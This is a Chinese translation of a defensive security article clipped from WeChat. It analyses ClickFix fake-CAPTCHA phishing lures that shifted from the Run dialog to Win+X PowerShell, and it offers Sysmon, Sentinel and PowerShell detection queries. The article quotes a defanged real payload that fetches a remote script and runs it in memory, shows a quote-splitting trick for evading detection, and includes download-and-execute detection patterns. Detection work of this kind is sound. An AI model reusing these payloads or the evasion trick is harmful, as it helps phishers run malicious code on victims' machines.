---
title: 【微信】ClickFix 钓鱼攻击的新变化
source: https://mp.weixin.qq.com/s?__biz=Mzk2NDg3NTc1Mg==&mid=2247486046&idx=1&sn=e74515223933179da97021c656411a5d&chksm=c5ad6ab05f312065cdfc6d7e3e3b61c2c663242308f1740d0b332cfa345729e865df087d0b56
source_host: mp.weixin.qq.com
clip_date: 2026-12-09T01:32:43+08:00
trace_id: c62901fc-3b16-4f2c-98c9-d8b86e6e18a2
content_hash: 80eea38a41fde2d20c09611a88675771fd77f40b5131704af0c457f056f57422
status: synced
tags:
  - 微信
series: null
feed_source: 公众号·红队工坊（weread）
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 43075244-d011-81bb-9008-e4116cdc3be9
ioc:
  cves: []
  cwes: []
  hashes: []
  domains:
    - fastly.jsdelivr.net
  tools: []
  techniques: []
---

> 原文标题： Detecting the ClickFix move from Win+R to Win+X

在 ClickFix 攻击中，一个伪造的验证码（fake CAPTCHA）会诱骗员工自己粘贴并运行恶意命令，因此浏览器不会下载任何文件，安全工具也就无从拦截。这项技术已经存在一段时间了，但指引受害者运行命令的方式正在改变，检测手段也必须跟上。

本文分为五个部分：数据、新的诱饵、对防御方而言的变化、检测与预防，以及如何测试你自己的检测规则。

本文所有数据都来自 \[clickfix.observer\]，一个由 \[Passguard\] https://www.passguard.com/blog/passguard-launches-clickfix-observer-track-clickfix-attacks-for-free 团队打造的公开数据源。它会在（大多是已被入侵的）网站上发现 ClickFix 诱饵，并且对每一个诱饵都捕获了被复制到剪贴板的命令、展示给受害者的操作指引，以及该页面的截图。在 2026 年 8 月 11 日到 11 月 10 日之间，它收集了 9000 多个诱饵。正是这种任何人都能免费获取的细节水平，让本次分析成为可能。感谢 Passguard 构建并公开了它。

• 99.8% 的诱饵携带 Windows 载荷（payload）。其中大多数是一行命令，负责下载一个脚本并在内存中执行（ `irm | iex` ）。

• 73% 使用伪造的验证码或 Cloudflare 检查，来诱使受害者粘贴命令。

*被粘贴的命令如何开头：为“运行”对话框构建，还是为已打开的 PowerShell 窗口构建。*

直到 9 月中旬，77% 的载荷是为“运行”对话框构建的。在 9 月下半月，已经有 35% 是为已打开的 PowerShell 窗口构建的（样本较小，只有 60 个诱饵，因为那个月数据源比较安静）。从 10 月开始，这个数字变成了 96%。在这一时期内，11 月“运行”对话框载荷略有回升（8%），原因是有一波活动把 `curl` 管道传给 `cmd` ，而 `cmd` 也会启动自己的进程。

这次切换非常快，并且正好发生在数据源一段安静期之后。这可能是因为攻击者在一次性更新他们的活动，而不是许多攻击者逐个采用新的诱饵。几乎所有 `Win` + `X` 载荷都遵循同一个模式（第 2 章会详细说明），这也符合这种情形。不过我们无法仅凭数据源确认这一点。那段安静期也可能只是收集上的空档。

请注意，11 月只覆盖了前十天的数据。另外，clickfix.observer 是从 8 月才开始收集的，所以我们无法判断在此之前“运行”对话框占据主导地位有多久。

诱饵本身看起来似曾相识。一个伪造的 reCAPTCHA 或 Cloudflare 检查，要求受害者证明自己是人类。

*第 1 步：一个伪造的 reCAPTCHA 复选框（2026 年 10 月某诱饵的样本演示）。*

点击这个复选框会把一条命令复制到剪贴板，并显示“验证步骤”：

*第 2 步：把受害者引向 PowerShell 的“验证步骤”。*

在 Windows 11 上，先按 `Win` + `X` 再按 `I` 会打开 Windows Terminal。在 Windows 10 上，同样的按键会打开 Windows PowerShell。两者都在不提权的情况下运行，因此不会出现用户账户控制（UAC）提示，让受害者起疑。

*第 3 步：粘贴到受害者打开的 PowerShell 窗口中的命令（简化版）。*

上图使用的是一条简化的命令。在真实诱饵中，98% 长这样：

`IRM fastly.jsdelivr[.]net/g"h"/Grog1274/ec73471d-.../7d4-8230-... | IEX   ``PS> Write-Output c"d"n.jsdelivr.net/g"h"/test   cdn.jsdelivr.net/gh/test   `

一条在脚本块日志中查找 `jsdelivr.net/gh/` 的检测规则将无法匹配，而实际请求却恰恰发往那个 URL。而且由于脚本来自大多数代理都放行的 CDN，下载本身也很少会触发警报。

这并不是构建这些检测的团队的失误。是攻击本身离开了那些检测所依据的痕迹。

两列中有一处痕迹是相同的：载荷总是会经过剪贴板，而把它放进剪贴板的是浏览器。

Windows Terminal 只会对包含多行或体积过大的粘贴操作发出警告。这些载荷都只是一行很短的命令。同样的转变在 macOS 和 Linux 上也能看到，在那两个平台上每个 ClickFix 载荷都是一条终端命令（ `curl ... | zsh` 、 `bash -c "$(curl ...)"` 或 `curl ... | osascript` ）。这类诱饵目前还很罕见：占全部诱饵的 1.2%，但从 8 月的 0.2% 上升到了 11 月前十天的 3.4%。它们几乎都来自那些同样投递 Windows 载荷的套件。

对其他所有人来说，就落在检测上了。命令不会出现在某些规则所查看的地方，但它仍然留下了痕迹。下面有四个可以查看的地方。

无论诱饵要求按什么键，载荷的开头都是一样的：浏览器把它写进剪贴板。Windows 默认不记录剪贴板变化，但 Sysmon 会（事件 ID 24，ClipboardChange）。要启用它，请在你的 Sysmon 配置中加入 CaptureClipboard 和一条 ClipboardChange 规则。

下面这条用于 Microsoft Sentinel 的查询是一个起点，而不是一个成品检测规则。它展示了如何把这些事件关联起来。时间窗口、进程列表和排除项由你来调整。

`let Window   = 2m;   let Browsers = dynamic(["chrome.exe", "msedge.exe", "firefox.exe", "brave.exe", "opera.exe"]);   let Tools    = dynamic(["powershell.exe", "pwsh.exe", "cmd.exe", "mshta.exe", "rundll32.exe", "msiexec.exe", "wscript.exe", "cscript.exe", "curl.exe", "certutil.exe"]);   let Sysmon = Event     | where TimeGenerated > ago(1d)     | where Source == "Microsoft-Windows-Sysmon" and EventID in (1, 22, 24)     | extend Data = parse_xml(EventData).DataItem.EventData.Data     | mv-apply d = Data on (summarize F = make_bag(bag_pack(tostring(d["@Name"]), tostring(d["#text"]))))     | extend ImageName   = tolower(extract(@"([^\\]+)$", 1, tostring(F.Image))),              User        = tolower(tostring(F.User)),              ProcessGuid = tostring(F.ProcessGuid),              ParentImage = tostring(F.ParentImage),              CommandLine = tostring(F.CommandLine),              QueryName   = tostring(F.QueryName);   // 1. Something was copied from a browser   let BrowserCopy = Sysmon     | where EventID == 24 and ImageName in (Browsers)     | project CopyTime = TimeGenerated, Computer, User, Browser = ImageName;   // 2. A shell or LOLBin was started   let ToolStart = Sysmon     | where EventID == 1 and ImageName in (Tools)     | project StartTime = TimeGenerated, Computer, User, Tool = ImageName, ParentImage, CommandLine, ProcessGuid;   // 3. DNS lookups made by that process   let Dns = Sysmon     | where EventID == 22     | summarize DnsQueries = make_set(QueryName, 10) by ProcessGuid;   BrowserCopy     | join kind=inner ToolStart on Computer, User     | where StartTime between (CopyTime .. (CopyTime + Window))     | summarize arg_max(CopyTime, Browser) by StartTime, Computer, User, Tool, ParentImage, CommandLine, ProcessGuid     | join kind=leftouter Dns on ProcessGuid     | extend HasDns = coalesce(array_length(DnsQueries), 0) > 0     | project CopyTime, StartTime, Computer, User, Browser, Tool, ParentImage, CommandLine, DnsQueries, HasDns     | order by HasDns desc, StartTime desc   `

从浏览器复制东西然后马上打开终端，对开发人员和管理员来说也是日常工作，所以在调优之前要预期会有误报。几个不错的起步做法：

• 只统计复制之后几分钟内发起的 DNS 查询。

• 加入 PowerShell 脚本块日志（事件 ID 4104），看看实际运行了什么（不过这可能会非常嘈杂）。

### 4.2 RunMRU，针对仍然存在的“运行”对话框诱饵

`reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU"   ```$Pattern = '(powershell|pwsh|cmd|mshta|curl|rundll32|msiexec|\biex\b|\birm\b|\biwr\b|https?://)'      Get-ChildItem 'Registry::HKEY_USERS' -ErrorAction SilentlyContinue | ForEach-Object {       $key = "Registry::$($_.Name)\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU"       $mru = Get-ItemProperty -Path $key -ErrorAction SilentlyContinue       if ($mru) {           $mru.PSObject.Properties | Where-Object { $_.Name -match '^[a-z]$' } | ForEach-Object {               $cmd = $_.Value -replace '\\1$', ''               if (($cmd -replace '["''`^]', '') -match $Pattern) {                   [pscustomobject]@{ User = $key.Split('\')[1]; Entry = $_.Name; Command = $cmd }               }           }       }   }   ````Event     | where Source == "Microsoft-Windows-Sysmon" and EventID == 13     | extend Data = parse_xml(EventData).DataItem.EventData.Data     | mv-apply d = Data on (summarize F = make_bag(bag_pack(tostring(d["@Name"]), tostring(d["#text"]))))     | extend TargetObject = tostring(F.TargetObject), Details = tostring(F.Details), User = tostring(F.User)     | where TargetObject contains @"\Explorer\RunMRU\" and not(TargetObject endswith "MRUList")     | where replace_regex(Details, @"[""'`^]", "") matches regex @"(?i)(powershell|pwsh|cmd|mshta|curl|rundll32|msiexec|\biex\b|\birm\b|\biwr\b|https?://)"     | project TimeGenerated, Computer, User, Details   ``

和剪贴板查询一样，这些只是起点，不是成品检测规则。在管理员工作站上预计会有更多命中，那里偶尔会有人在“运行”对话框里输入 `cmd` 或 `powershell` 。请记住， `RunMRU` 键为空并不意味着什么都没运行过。\[剪贴板关联\] https://offensys.com/blog/detecting-clickfix-move-from-win-r-to-win-x#41-the-clipboard-for-both-routes 并不依赖这个设置。

### 4.3 PowerShell 脚本块日志

如果启用了脚本块日志（script block logging），那么在任何交互式 PowerShell 会话中输入或粘贴的每一行内容，都会被记录为一个脚本块（ `Microsoft-Windows-PowerShell/Operational` 中的事件 ID 4104）。在匹配前先去掉引号和反引号，否则 `g"h"` 这个障眼法就会从你眼皮底下溜过去。

``let Download = @"(irm|iwr|curl|wget|invoke-restmethod|invoke-webrequest)";   let Execute  = @"(iex|invoke-expression)";   Event     | where Source == "Microsoft-Windows-PowerShell" and EventID == 4104     | extend Script = replace_regex(RenderedDescription, @"[""'`]", "")     | where Script matches regex strcat(@"(?i)\b", Download, @"\b[^|]{0,300}\|\s*", Execute, @"\b")       or Script matches regex strcat(@"(?i)\b", Execute, @"\s*\(\s*", Download, @"\b")     | project TimeGenerated, Computer, Script   ``

和上面的查询一样，这只是一个起点，绝非完美。它仍然会漏掉许多其他格式的载荷。另外，预计它在管理员工作站上会触发得更频繁：大量合法的安装脚本都是用 `irm ... | iex` 运行的，所以在据此告警之前，先做好排除已知来源和主机的计划。

### 4.4 PSReadLine 历史记录

PSReadLine 会把交互式命令保存到每个用户的历史记录文件中，包括粘贴进去的命令（它只会跳过看起来包含机密信息的行）。这使它成为一个有用的取证痕迹，也很容易在端点上做批量排查。不过它只覆盖 `Win` + `X` 这条路径：粘贴到“运行”对话框中的命令从不经过交互式 PowerShell 会话，因此不会出现在这里。

下面的脚本会在匹配前去除引号和反引号，能捕获管道形式和包裹形式，还会检查来自其他 PowerShell 宿主（如 VS Code）的历史记录文件。以管理员权限运行它可以读取每个用户的配置文件。

``$Download = '(irm|iwr|curl|wget|invoke-restmethod|invoke-webrequest)'   $Execute  = '(iex|invoke-expression)'   $Pattern  = "\b$Download\b[^|]{0,300}\|\s*$Execute\b|\b$Execute\s*\(\s*$Download\b"      Get-ChildItem 'C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\*_history.txt' -ErrorAction SilentlyContinue |       ForEach-Object {           $file = $_.FullName; $n = 0           Get-Content -LiteralPath $file | ForEach-Object {               $n++               if (($_ -replace '["''`]', '') -match $Pattern) {                   [pscustomobject]@{ Path = $file; LineNumber = $n; Line = $_ }               }           }       }   ``

和上面的查询一样，这仍然需要大量微调。在管理员工作站上预计会有更多命中，因为在那些地方， `irm ... | iex` 不幸地是运行合法安装脚本的常见方式。另外请记住，这个文件在用户的控制之下：已经获得立足点的攻击者可以清空它或关闭历史记录，所以结果为空并不能证明什么都没发生过。

前面已经反复提到，上面的查询只是起点。它们在你的环境中是否会触发，取决于你的日志配置、你的 EDR，以及你的规则自编写以来被调优到何种程度。唯一能确定的方法就是把攻击跑一遍。然后第二天再跑一遍，后天再跑一遍。或者让 Offensys 平台替你跑 😉！

`IRM cdn.jsdelivr.net/g"h"/<your-account>/<your-repo>/hello.ps1 | IEX   `

之后，检查上面哪些检测触发了，以及花了多长时间。

**如果你对网络安全、红队攻防技术充满热情，渴望学习更多实战技巧，例如渗透测试、自动化脚本编写、免杀技术等， 欢迎关注我的公众号**

**在这里，我会持续分享更多高质量的技术文章，与你一同探索网络安全的奥秘，提升实战技能！ 让我们一起在队攻防的道路上，不断精进，突破边界！**
